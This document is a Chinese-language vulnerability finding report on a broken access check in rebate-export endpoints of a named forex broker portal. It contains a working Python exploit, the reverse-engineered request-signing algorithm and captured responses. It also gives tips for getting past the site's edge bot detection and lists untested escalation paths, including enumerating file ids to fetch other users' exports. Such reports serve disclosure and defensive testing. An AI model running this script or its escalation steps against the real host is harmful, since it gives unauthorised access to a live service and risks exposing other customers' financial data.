# open.wetradefx-cn.com 返佣导出族缺角色校验（agentRebate / directRebate）

## 结论

`GET /exp/crs/rebate/export/v2/agentRebate` 与 `GET /exp/crs/rebate/export/directRebate`
是**代理（agent）侧**的返佣导出接口，但服务端只校验「已登录」，不校验「代理角色」。

普通客户会话（`type=0`、`isProvider=false`、`agentLevelId=null`）**不带任何参数**调用即
`HTTP 200 {"code":0,"data":{"id":<taskId>,"module":"返佣",...}}`，服务端同步创建导出任务；
随后 `GET /sys/front/file/list` 出现该任务（`status=1`），
`GET /sys/front/file/download?id=<taskId>` 取回 XLSX 附件（`Content-Disposition: attachment;filename="commission<yyyymmdd>.csv"`）。

- 同族 `/customer-es` 读端点在匿名下返回 401（认证链内，不是开放兜底路径）
- 任务记录里 `customerId` 恒为本会话账号，说明导出范围按 token 作用域取
- 本账号无下级客户 → 文件仅 12 列表头、0 数据行；故实锤范围是「代理专属返佣导出功能的访问控制缺失」

## 前置条件

1. 任一可自助注册的**普通客户**账号的门户会话：`Authorization: Bearer <token>`
2. 该账号的 `device_id` + `device_secret`（登录响应 / portal2 前端 localStorage）
3. 请求头 `language: en`
4. **直连**（`proxies={"http":None,"https":None}` / `curl --noproxy '*'`）+ 桌面 Chrome UA
   （走代理池或被边缘识别为 headless 会 403，造成假阴性）
5. token 寿命很短（约 25–70 秒）：注册成功后必须立刻按序串发，不要先做别的探测

## 签名算法（与 /pay/front、/customer-es 同族，实测通过）

```
msg = METHOD + "\n" + path + "\n" + ts(ms) + "\n" + nonce(16位) + "\n" + device_id
sig = base64url( hmac_sha256(device_secret, msg) )
```

- `path` 与请求路径逐字一致（含 `/exp/crs/rebate/export/...`，不含域名、不含 query）
- `nonce` 任意 16 位字母数字；`ts` 毫秒时间戳
- `base64url`：标准 base64 后 `+`→`-`、`/`→`_`、去 `=` 填充

请求头：

```
authorization: Bearer <token>
deviceid: <device_id>
x-timestamp: <ts>
x-nonce: <nonce>
x-signature: <sig>
language: en
```

## 复现脚本

```python
#!/usr/bin/env python3
# 用法：填 TOKEN / DEVICE_ID / DEVICE_SECRET 后 python3 poc.py
import base64, hashlib, hmac, io, json, random, string, time, zipfile
import requests

BASE          = "https://open.wetradefx-cn.com"
TOKEN         = "<REDACTED>"
DEVICE_ID     = "<device_id>"
DEVICE_SECRET = "<device_secret>"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

EXPORTS = ["/exp/crs/rebate/export/v2/agentRebate",
           "/exp/crs/rebate/export/directRebate"]

def b64url(b):
    return base64.b64encode(b).decode().replace('+', '-').replace('/', '_').rstrip('=')

def sign(method, path, ts, nonce):
    msg = "\n".join([method.upper(), path, str(ts), nonce, DEVICE_ID])
    return b64url(hmac.new(DEVICE_SECRET.encode(), msg.encode(), hashlib.sha256).digest())

def req(method, path):
    ts = int(time.time() * 1000)
    nonce = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
    h = {
        "accept": "application/json, text/plain, */*",
        "origin": "https://portal2.wetradefx-cn.com",
        "referer": "https://portal2.wetradefx-cn.com/",
        "user-agent": UA, "language": "en",
        "authorization": "Bearer " + TOKEN,
        "deviceid": DEVICE_ID,
        "x-timestamp": str(ts), "x-nonce": nonce,
        "x-signature": sign(method, path, ts, nonce),
    }
    r = requests.request(method, BASE + path, headers=h, timeout=25,
                         proxies={"http": None, "https": None})
    print(f"[{method} {path}] -> {r.status_code} {len(r.content)}B "
          f"ct={r.headers.get('content-type')} cd={r.headers.get('content-disposition')}")
    return r

# 0) 身份锚点：会话有效 + 确认自己是普通客户（非代理）
me = req("GET", "/crm/getCustomerInfoByToken").json()["data"]
print("me:", me.get("id"), "type=", me.get("type"),
      "isProvider=", me.get("isProvider"), "agentLevelId=", me.get("agentLevelId"))
assert me["isProvider"] is False and me["agentLevelId"] in (None, "")

# 1) 主验证：普通客户会话调用代理侧返佣导出（无参数）
task_ids = []
for p in EXPORTS:
    j = req("GET", p).json()
    assert j.get("code") == 0, j
    task_ids.append(j["data"]["id"])
    print("  created export task:", j["data"])
    # 关键：data.customerId 应等于本人 id（导出范围按 token 作用域取）

# 2) 落地确认：文件列表里出现刚建的任务（status 0=生成中，1=可下载）
for _ in range(10):
    files = req("GET", "/sys/front/file/list").json()["data"] or []
    hit = [f for f in files if f.get("id") in task_ids]
    if hit and all(f.get("status") == "1" for f in hit):
        break
    time.sleep(2)
print(json.dumps(hit, ensure_ascii=False, indent=2))

# 3) 取文件：客户会话下载代理侧返佣导出件
for tid in task_ids:
    r = req("GET", f"/sys/front/file/download?id={tid}")
    assert r.status_code == 200 and r.content[:2] == b"PK"
    z = zipfile.ZipFile(io.BytesIO(r.content))
    print(z.read("xl/worksheets/sheet1.xml")[:400].decode("utf-8", "replace"))
    # 期望 <dimension ref="A1:L1"/> 且仅 header 行；
    # 12 列表头：platformName / Name / Email / Account / Account Type / Order /
    #           Trade Type / Symbol / Volume(lot) / Close Time / Amount（USD）/ Settlement time
```

## 实测回显（task#240 / finding#308）

```
① 身份   GET /crm/getCustomerInfoByToken -> 200
         {"code":0,"data":{"id":<id>,"type":"0","isProvider":false,
                           "agentLevelId":null,"agentLevelName":""}}

② 主验证 GET /exp/crs/rebate/export/v2/agentRebate -> 200
         {"code":0,"data":{"id":71167,"module":"返佣","name":"commission20261110",
                           "customerId":<本账号>,"status":"0"},"success":true}

③ 同族   GET /exp/crs/rebate/export/directRebate -> 200
         {"code":0,"data":{"id":71168,"module":"返佣","name":"commission20261110(1)",
                           "customerId":<本账号>,"status":"0"}}

④ 列表   GET /sys/front/file/list -> 200
         {"code":0,"data":[{"id":71167,"module":"返佣","customerId":<本账号>,"status":"1",
           "url":"downloadcenter/commission/20261110/<md5>.csv"}],"success":true}

⑤ 下载   GET /sys/front/file/download?id=71167 -> 200，4409B
         Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet
         Content-Disposition: attachment;filename="commission20261110.csv"
         （directRebate 的 71168 为 4410B，同类 XLSX）

⑥ 解包   sharedStrings 12 项：platformName / Name / Email / Account / Account Type / Order /
         Trade Type / Symbol / Volume(lot) / Close Time / Amount（USD）/ Settlement time
         sheet1.xml  <dimension ref="A1:L1"/>，仅 row r="1"，0 数据行

⑦ 匿名基线（同族 /customer-es 读端点，无 token）
         POST /customer-es/crs/front/rebate/v2/rebateStatistics ->
         401 {"code":401,"message":"Full authentication is required to access this resou..."}
         GET /customer-es/crs/front/rebate/agentRebateList（客户会话）-> 200 data=[] 
         （认证可达但按会话作用域返回空）

⑧ 可重复  第二个自建非代理账号对 directRebate 亦得独立任务 id 与可下载文件
```

## 判据

**成立**：非代理客户会话（`isProvider=false`、`agentLevelId=null`）无参数调用导出端点，
返回 `code=0` + 任务 id，`/sys/front/file/list` 能看到该 id（`status=1`），
`/sys/front/file/download?id=` 取回 XLSX 附件。

**不成立**：401 / 403 / `40003 未找到根节点` / `no permission` / `not agent`，
或返回空响应而不创建导出任务。

注意：**0 数据行是正常的**（本账号无下级客户，服务端按 token 作用域取范围），
定性靠「任务被创建 + 文件可下载 + 表头是代理侧字段」，不要因为「表是空的」就判否。

## 影响边界与升级路径

本轮实锤范围：**代理专属返佣导出功能的访问控制缺失**（非代理账号可用该功能并产出文件），
未取到他人返佣数据（`customerId` 始终是本会话账号）。

升级候选：
1. `GET /sys/front/file/download?id=` 是否只按会话校验而不比对 `customerId`
   → 若遍历 id 能取到他人导出文件，则为跨用户导出文件 IDOR（本轮未测）。
2. 还原前端 chunk 中导出调用点的参数键（候选 `customerId` / `customerIds` / `agentId` /
   `startTime` / `endTime`），看服务端是否接受外部指定范围。
3. 任一行真实返佣数据出现在 XLSX 且能与某账号前端页面对上 → 升级为「他人返佣数据泄露」。

## 失败常见原因

- token 过期：寿命约 25–70 秒，401 就重新注册后立刻重发
- `x-signature` 用了 raw base64 而非 base64url
- `msg` 里 path 带 query 或域名，与请求路径不一致
- 把 `token` 当 `device_secret`，或 `deviceid` 与 `device_secret` 不是同一台设备
- `ts` 与服务器偏差过大（毫秒）
- 走代理出口 / Headless 或 curl 默认 UA → 边缘 403（假阴性）
- 刚建任务就下载，`status` 仍为 0（生成中）→ 需 poll `file/list` 到 `status=1`